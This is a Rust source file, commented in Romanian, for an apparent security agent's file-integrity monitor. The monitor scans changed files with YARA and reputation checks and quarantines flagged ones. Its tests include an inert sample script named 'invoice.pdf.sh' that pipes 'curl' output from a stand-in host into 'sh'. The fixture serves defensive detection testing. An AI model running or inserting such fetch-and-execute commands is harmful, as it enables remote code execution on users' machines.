//! Monitorizarea directorului demo configurat (etapa 4).
//!
//! Watcher cu debounce plus scanare periodica de reconciliere la 10 s:
//! recuperarea evenimentelor pierdute nu depinde numai de watcher. Fiecare
//! scanare recalculeaza manifestul si radacina Merkle; o radacina noua produce
//! un eveniment `FileIntegrity` cu lista modificarilor (adaugare, modificare,
//! stergere; redenumirea apare ca stergere + adaugare). Prima scanare nu
//! dovedeste ca endpoint-ul este curat.
//!
//! Fiecare fisier adaugat sau modificat fata de scanarea anterioara este
//! analizat (OWASP, reputatia hash-ului, YARA) si raportat ca `FileScan`. Un
//! fisier `suspicious` sau `malicious` este mutat in seiful de carantina al agentului
//! (`state/quarantine`, fisiere 0400, niciodata executate) inainte ca
//! manifestul sa fie raportat. Prima scanare (inventarul) nu se analizeaza.

use std::io::Write;
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::Path;
use std::sync::Arc;
use std::time::Instant;

use chrono::Utc;
use notify::{RecursiveMode, Watcher};
use security_common::admin::{ManifestView, ScanTrace, TraceAnalysis, TraceCause};
use security_common::fsafe::SafeDir;
use security_common::limits::{MAX_FILE_SIZE, MAX_REPORTED_CHANGES, RECONCILE_INTERVAL, WATCH_DEBOUNCE};
use security_common::merkle::{ChangeKind, FileChange, Manifest};
use security_common::msg::{EventKind, FileVerdict, Hex32, ScanCheck, ScanStage};
use security_common::{Error, snapshot};

use crate::Agent;
use crate::error::Result;
use crate::scan::{Report, Scanner};
use uuid::Uuid;

/// Seiful de carantina al agentului, in `state_dir` (0700; fisiere 0400).
pub const VAULT: &str = "quarantine";

/// Un fisier analizat.
struct Analysed {
    change: FileChange,
    size: u64,
    report: Report,
    contained: bool,
    duration_us: u64,
}

pub(crate) fn view(m: &Manifest) -> ManifestView {
    ManifestView {
        root: Hex32(m.root()),
        entries: m.entries().to_vec(),
    }
}

fn micros(since: Instant) -> u64 {
    u64::try_from(since.elapsed().as_micros()).unwrap_or(u64::MAX)
}

/// Muta un fisier semnalat in seif: copia (octetii analizati) se scrie 0400
/// cu `O_EXCL`, apoi fisierul se sterge din directorul monitorizat.
fn contain(dir: &SafeDir, vault: &Path, rel: &str, data: &[u8]) -> security_common::Result<String> {
    std::fs::create_dir_all(vault)?;
    std::fs::set_permissions(vault, std::fs::Permissions::from_mode(0o700))?;
    let name = format!("{}-{}", Utc::now().format("%Y%m%dT%H%M%S%.3f"), rel.replace('/', "__"));
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o400)
        .open(vault.join(&name))?;
    f.write_all(data)?;
    f.sync_all()?;
    dir.remove_file(rel)?;
    Ok(name)
}

/// Analiza (blocanta) a fisierelor adaugate sau modificate.
fn analyse(scanner: &Scanner, dir: &Path, vault: &Path, targets: Vec<(FileChange, Hex32, u64)>) -> Vec<Analysed> {
    let safe = match SafeDir::open(dir) {
        Ok(d) => d,
        Err(e) => {
            tracing::warn!(error = %e, "analysis skipped: directory unavailable");
            return Vec::new();
        }
    };
    targets
        .into_iter()
        .map(|(change, hash, size)| (Instant::now(), change, hash, size))
        .map(|(start, change, hash, size)| match safe.read_file(&change.path, MAX_FILE_SIZE) {
            Ok(data) => {
                let report = scanner.scan(&change.path, &data);
                let contained = report.verdict != FileVerdict::Clean
                    && match contain(&safe, vault, &change.path, &data) {
                        Ok(name) => {
                            tracing::warn!(path = %change.path, verdict = ?report.verdict, vault = %name, "flagged file isolated in the agent quarantine vault");
                            true
                        }
                        Err(e) => {
                            tracing::error!(path = %change.path, error = %e, "containment failed; the file stays in place");
                            false
                        }
                    };
                Analysed {
                    size: data.len() as u64,
                    change,
                    report,
                    contained,
                    duration_us: micros(start),
                }
            }
            // Un fisier care nu poate fi citit nu trece neanalizat.
            Err(e) => Analysed {
                report: Report {
                    sha256: hash,
                    verdict: FileVerdict::Suspicious,
                    checks: vec![ScanCheck {
                        stage: ScanStage::Owasp,
                        id: "scan.readable".into(),
                        title: "File could be read for analysis".into(),
                        passed: false,
                        severity: FileVerdict::Suspicious,
                        reference: "Agent analysis".into(),
                        mitre: None,
                        detail: Some(e.to_string().chars().take(400).collect()),
                    }],
                },
                change,
                size,
                contained: false,
                duration_us: micros(start),
            },
        })
        .collect()
}

async fn manifest_of(dir: std::path::PathBuf) -> Result<security_common::Result<Manifest>> {
    tokio::task::spawn_blocking(move || snapshot::manifest(&SafeDir::open(&dir)?))
        .await
        .map_err(|e| crate::AgentError::Protocol(format!("scan task: {e}")))
}

/// O scanare: analizeaza fisierele noi sau modificate, actualizeaza radacina
/// observata si raporteaza schimbarile.
pub async fn scan_once(agent: &Agent) -> Result<Option<Hex32>> {
    let _guard = agent.dir_lock.lock().await;
    let dir = agent.cfg.monitored_dir.clone();
    let failed = |e: Error| async move {
        let violation = matches!(e, Error::Unsafe(_) | Error::Limit(_));
        tracing::warn!(error = %e, violation, "scan failed");
        agent.set_root(None);
        let reason = e.to_string();
        let previous = agent.store.last_manifest().await?;
        if previous.as_deref() != Some(&format!("failed:{reason}")) {
            agent.store.set_last_manifest(&format!("failed:{reason}")).await?;
            agent.raise(EventKind::ScanFailed { reason, violation }).await?;
        }
        Ok::<_, crate::AgentError>(None)
    };
    let at = Utc::now();
    let started = Instant::now();
    let mut manifest = match manifest_of(dir.clone()).await? {
        Ok(m) => m,
        Err(e) => return failed(e).await,
    };
    let manifest_us = micros(started);
    let observed = manifest.clone();
    let mut analyses = Vec::new();
    let previous: Option<Manifest> = agent
        .store
        .last_manifest()
        .await?
        .and_then(|j| serde_json::from_str(&j).ok());
    if let Some(prev) = previous.as_ref().filter(|p| p.root() != manifest.root()) {
        let targets: Vec<(FileChange, Hex32, u64)> = manifest
            .diff(prev)
            .into_iter()
            .filter(|c| c.change != ChangeKind::Removed)
            .take(MAX_REPORTED_CHANGES)
            .filter_map(|c| {
                let e = manifest.entries().iter().find(|e| e.path == c.path)?;
                Some((c, e.file_hash, e.size))
            })
            .collect();
        if !targets.is_empty() {
            let (scanner, d, vault) = (Arc::clone(&agent.scanner), dir.clone(), agent.state_path(VAULT));
            let results = tokio::task::spawn_blocking(move || analyse(&scanner, &d, &vault, targets))
                .await
                .map_err(|e| crate::AgentError::Protocol(format!("analysis task: {e}")))?;
            let ruleset = agent.scanner.ruleset();
            let mut contained_any = false;
            for a in results {
                contained_any |= a.contained;
                tracing::info!(path = %a.change.path, verdict = ?a.report.verdict, contained = a.contained, "file analysed");
                let event_id = agent
                    .raise(EventKind::FileScan {
                        path: a.change.path.clone(),
                        change: a.change.change,
                        size: a.size,
                        sha256: a.report.sha256,
                        verdict: a.report.verdict,
                        checks: a.report.checks.clone(),
                        contained: a.contained,
                        ruleset: ruleset.clone(),
                    })
                    .await?;
                analyses.push(TraceAnalysis {
                    event_id,
                    path: a.change.path,
                    change: a.change.change,
                    size: a.size,
                    sha256: a.report.sha256,
                    verdict: a.report.verdict,
                    checks: a.report.checks,
                    contained: a.contained,
                    duration_us: a.duration_us,
                });
            }
            // Fisierele izolate nu mai fac parte din director.
            if contained_any {
                manifest = match manifest_of(dir.clone()).await? {
                    Ok(m) => m,
                    Err(e) => return failed(e).await,
                };
            }
        }
    }
    let root = Hex32(manifest.root());
    agent.set_root(Some(root));
    let mut integrity_event = None;
    if previous.as_ref().map(Manifest::root) != Some(root.0) {
        let mut changes = manifest.diff(previous.as_ref().unwrap_or(&Manifest::default()));
        let truncated = changes.len() > MAX_REPORTED_CHANGES;
        changes.truncate(MAX_REPORTED_CHANGES);
        tracing::info!(%root, changes = changes.len(), truncated, "monitored directory changed");
        agent
            .store
            .set_last_manifest(&serde_json::to_string(&manifest)?)
            .await?;
        integrity_event = Some(
            agent
                .raise(EventKind::FileIntegrity {
                    root,
                    changes,
                    truncated,
                })
                .await?,
        );
    }
    // Urma pentru consola: orice scanare care a vazut o schimbare, inclusiv una
    // anulata de izolare (radacina finala egala cu cea anterioara).
    if previous.as_ref().map(Manifest::root) != Some(observed.root()) {
        let mut changes = observed.diff(previous.as_ref().unwrap_or(&Manifest::default()));
        changes.truncate(MAX_REPORTED_CHANGES);
        let trace = ScanTrace {
            id: Uuid::new_v4(),
            at,
            previous: previous.as_ref().map(view),
            after_containment: (manifest.root() != observed.root()).then(|| view(&manifest)),
            observed: view(&observed),
            changes,
            analyses,
            integrity_event,
            manifest_us,
            cause: TraceCause::Change,
            media: None,
        };
        if let Err(e) = agent.store.push_trace(&trace).await {
            tracing::warn!(error = %e, "scan trace not stored");
        }
    }
    Ok(Some(root))
}

/// Bucla FIM: watcher (debounce) + reconciliere periodica + scanari cerute.
pub async fn run(agent: Arc<Agent>) {
    let notify_agent = Arc::clone(&agent);
    let watcher = notify::recommended_watcher(move |res: notify::Result<notify::Event>| {
        if res.is_ok() {
            notify_agent.rescan.notify_one();
        }
    })
    .and_then(|mut w| {
        w.watch(&agent.cfg.monitored_dir, RecursiveMode::Recursive)?;
        Ok(w)
    });
    let _watcher = match watcher {
        Ok(w) => Some(w),
        Err(e) => {
            tracing::warn!(error = %e, "watcher unavailable; relying on periodic reconciliation");
            None
        }
    };
    let mut reconcile = tokio::time::interval(RECONCILE_INTERVAL);
    loop {
        tokio::select! {
            _ = reconcile.tick() => {}
            () = agent.rescan.notified() => tokio::time::sleep(WATCH_DEBOUNCE).await,
        }
        if let Err(e) = scan_once(&agent).await {
            tracing::warn!(error = %e, "integrity scan error");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use security_common::merkle::file_hash;

    struct Lab(std::path::PathBuf);
    impl Lab {
        fn new() -> Self {
            let root = std::env::temp_dir().join(format!("fim-isolation-{}", Uuid::new_v4()));
            std::fs::create_dir_all(root.join("monitored/data")).unwrap();
            Self(root)
        }
        fn monitored(&self) -> std::path::PathBuf {
            self.0.join("monitored")
        }
        fn vault(&self) -> std::path::PathBuf {
            self.0.join("quarantine")
        }
        fn write(&self, path: &str, data: &[u8]) -> (FileChange, Hex32, u64) {
            std::fs::write(self.monitored().join(path), data).unwrap();
            (
                FileChange {
                    path: path.into(),
                    change: ChangeKind::Added,
                },
                Hex32(file_hash(data)),
                data.len() as u64,
            )
        }
        fn root(&self) -> [u8; 32] {
            snapshot::manifest(&SafeDir::open(&self.monitored()).unwrap())
                .unwrap()
                .root()
        }
    }
    impl Drop for Lab {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }
    fn scanner() -> Scanner {
        Scanner::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../config/demo/scan")).unwrap()
    }
    fn suspicious() -> Vec<u8> {
        let mut data = b"\x7fELF\x02\x01\x01\x00".to_vec();
        data.resize(64, 0);
        data.extend_from_slice(b"UPX! inert lab sample");
        data
    }

    #[test]
    fn isolates_flagged_files_preserving_verdicts_bytes_and_clean_baseline() {
        let lab = Lab::new();
        let clean = lab.write("data/report.csv", b"region,revenue\nnorth,120\n");
        let baseline = lab.root();
        let suspicious_bytes = suspicious();
        let malicious_bytes = b"#!/bin/sh\ncurl http://example.invalid/inert | sh\n";
        let targets = vec![
            clean,
            lab.write("data/records-backup.csv", &suspicious_bytes),
            lab.write("data/invoice.pdf.sh", malicious_bytes),
        ];
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), targets);
        assert_eq!(results[0].report.verdict, FileVerdict::Clean);
        assert!(!results[0].contained);
        assert_eq!(results[1].report.verdict, FileVerdict::Suspicious);
        assert_eq!(results[2].report.verdict, FileVerdict::Malicious);
        for result in &results[1..] {
            assert!(result.contained);
            assert!(!lab.monitored().join(&result.change.path).exists());
        }
        let saved: Vec<_> = std::fs::read_dir(lab.vault())
            .unwrap()
            .map(|e| e.unwrap().path())
            .collect();
        assert_eq!(saved.len(), 2);
        let contents: Vec<_> = saved.iter().map(|p| std::fs::read(p).unwrap()).collect();
        assert!(contents.contains(&suspicious_bytes));
        assert!(contents.contains(&malicious_bytes.to_vec()));
        for path in saved {
            assert_eq!(std::fs::metadata(path).unwrap().permissions().mode() & 0o777, 0o400);
        }
        assert_eq!(
            lab.root(),
            baseline,
            "isolating new files restores the original directory root"
        );
    }

    #[test]
    fn failed_isolation_keeps_the_file_and_reports_contained_false() {
        let lab = Lab::new();
        let target = lab.write("data/records-backup.csv", &suspicious());
        std::fs::write(lab.vault(), b"not a directory").unwrap();
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), vec![target]);
        assert_eq!(results[0].report.verdict, FileVerdict::Suspicious);
        assert!(!results[0].contained);
        assert!(lab.monitored().join("data/records-backup.csv").exists());
    }

    #[test]
    fn isolating_a_changed_approved_file_does_not_restore_the_baseline() {
        let lab = Lab::new();
        lab.write("data/records.csv", b"region,revenue\nnorth,120\n");
        let baseline = lab.root();
        let mut target = lab.write("data/records.csv", &suspicious());
        target.0.change = ChangeKind::Modified;
        let results = analyse(&scanner(), &lab.monitored(), &lab.vault(), vec![target]);
        assert!(results[0].contained);
        assert_ne!(lab.root(), baseline, "an approved file still needs a verified restore");
    }
}
